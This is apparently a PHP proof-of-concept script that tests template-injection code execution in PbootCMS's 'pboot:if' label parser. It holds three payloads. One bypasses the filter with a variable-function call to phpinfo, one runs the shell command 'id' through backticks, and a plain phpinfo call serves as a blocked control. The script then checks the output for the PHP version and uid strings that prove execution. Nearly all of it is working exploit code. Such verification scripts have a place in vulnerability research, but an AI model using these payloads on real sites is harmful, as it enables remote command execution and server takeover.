<?php
define('IS_INDEX', true);
define('URL_BLIND', 'home');
// 将本文件放到 PbootCMS 站点根目录后执行：
//   /opt/php74/bin/php verify_if.php
require __DIR__ . '/core/init.php';

$pc = new \app\home\controller\ParserController();

$payloads = array(
    'A_variable_function' => "{pboot:if(1);\$f='phpinfo';\$f();//)}ok{/pboot:if}",
    'B_backtick_exec'     => "{pboot:if(1);echo`id`;//)}ok{/pboot:if}",
    'C_plain_blocked'     => "{pboot:if(1);phpinfo();//)}ok{/pboot:if}",
);

foreach ($payloads as $name => $p) {
    echo "\n===== $name =====\n";
    echo "payload: $p\n";
    echo "--- output ---\n";
    ob_start();
    $ret = $pc->parserIfLabel($p);
    $side = ob_get_clean();
    echo "side_effect_len=" . strlen($side) . "\n";
    // CLI 下 phpinfo 输出为纯文本（PHP Version => 7.4.33），Web 下为 HTML，两种格式都匹配
    if (preg_match('/(PHP\s+Version\s*(?:=>)?\s*[0-9][0-9.]*)/', $side, $m)) {
        echo "HIT_PHPINFO: " . $m[1] . "\n";
    }
    if (preg_match('/uid=\d+\([^)]+\)/', $side, $m2)) {
        echo "HIT_CMD: " . $m2[0] . "\n";
    }
    echo "returned: " . substr(trim($ret), 0, 80) . "\n";
}
